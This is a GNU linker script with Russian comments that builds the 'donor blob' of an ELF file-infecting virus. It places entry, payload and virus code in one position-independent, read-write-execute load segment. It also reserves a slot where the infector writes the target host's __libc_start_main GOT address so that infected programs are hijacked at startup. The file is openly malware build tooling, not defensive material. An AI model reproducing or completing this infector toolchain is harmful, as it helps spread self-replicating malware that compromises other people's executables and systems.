/*
 * blob.ld — линкер-скрипт донорского блоба.
 *
 * Собирает entry+payload+virus в один плоский образ по адресу 0x1000:
 * код (.text), константы (.rodata) и инициализированные данные (.data)
 * идут подряд, затем слот v_blob_config (16 байт — туда инфектор пишет
 * GOT-адрес __libc_start_main целевого хоста), затем .bss.
 * Всё это — один PT_LOAD с флагами RWE (p_memsz > p_filesz: хвост .bss
 * обнулится загрузчиком сам).
 *
 * Весь код собран как PIC (только RIP-relative адресация), поэтому сырой
 * образ (objcopy -O binary) можно пересаживать по любому vaddr.
 *
 * Символы v_blob_start / v_blob_config / v_blob_end / v_entry используются
 * инфектором для вычисления смещений.
 */
OUTPUT_FORMAT("elf64-x86-64")

SECTIONS
{
  . = 0x1000;
  v_blob_start = .;
  .blob : {
    *(.text .text.*)
    *(.rodata .rodata.* .rodata1)
    *(.data .data.*)
    . = ALIGN(8);
    v_blob_config = .;
    . += 16;
    v_blob_end = .;
    *(.bss .bss.* COMMON)
  } :blob
  /DISCARD/ : {
    *(.comment)
    *(.note .note.*)
    *(.eh_frame .eh_frame_hdr)
    *(.gnu.build.attributes)
  }
}

PHDRS
{
  blob PT_LOAD FLAGS(7);
}
